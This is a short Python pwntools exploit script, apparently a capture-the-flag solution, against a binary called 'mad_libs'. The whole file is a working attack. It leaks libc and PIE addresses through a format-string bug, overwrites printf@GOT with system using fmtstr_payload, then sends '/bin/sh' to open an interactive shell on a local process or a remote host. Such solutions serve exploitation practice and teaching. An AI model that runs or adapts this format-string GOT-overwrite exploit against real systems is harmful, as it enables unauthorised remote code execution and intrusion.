#!/usr/bin/env python3
from pwn import *

context.binary = ELF('./mad_libs')
context.log_level = 'info'

LIBC_RET_OFFSET = 0x2a1ca
MAIN_OFFSET = 0x11c9
PRINTF_GOT_OFFSET = 0x4010
FMT_OFFSET = 8

def conn():
    if args.REMOTE:
        return remote(args.HOST or 'localhost', int(args.PORT or 26003))
    return process('./mad_libs')

def solve():
    p = conn()
    libc = ELF('./libc.so.6')

    p.recvuntil(b'blanks!')

    p.sendlineafter(b'> ', b'%43$p|%47$p')
    resp = p.recvline().strip().decode()
    parts = resp.split('|')
    libc_ret = int(parts[0], 16)
    main_addr = int(parts[1], 16)

    libc.address = libc_ret - LIBC_RET_OFFSET
    pie_base = main_addr - MAIN_OFFSET
    system_addr = libc.symbols['system']
    printf_got = pie_base + PRINTF_GOT_OFFSET

    log.info(f'PIE base:    {pie_base:#x}')
    log.info(f'libc base:   {libc.address:#x}')
    log.info(f'system:      {system_addr:#x}')
    log.info(f'printf@GOT:  {printf_got:#x}')

    payload = fmtstr_payload(FMT_OFFSET, {printf_got: system_addr & 0xffffffffffff},
                             write_size='byte')
    assert len(payload) <= 255, f'payload too long: {len(payload)}'
    p.sendlineafter(b'> ', payload)
    log.info('printf@GOT overwritten')

    import time
    time.sleep(0.3)
    p.sendline(b'/bin/sh')

    log.success('shell!')
    p.interactive()

if __name__ == '__main__':
    solve()
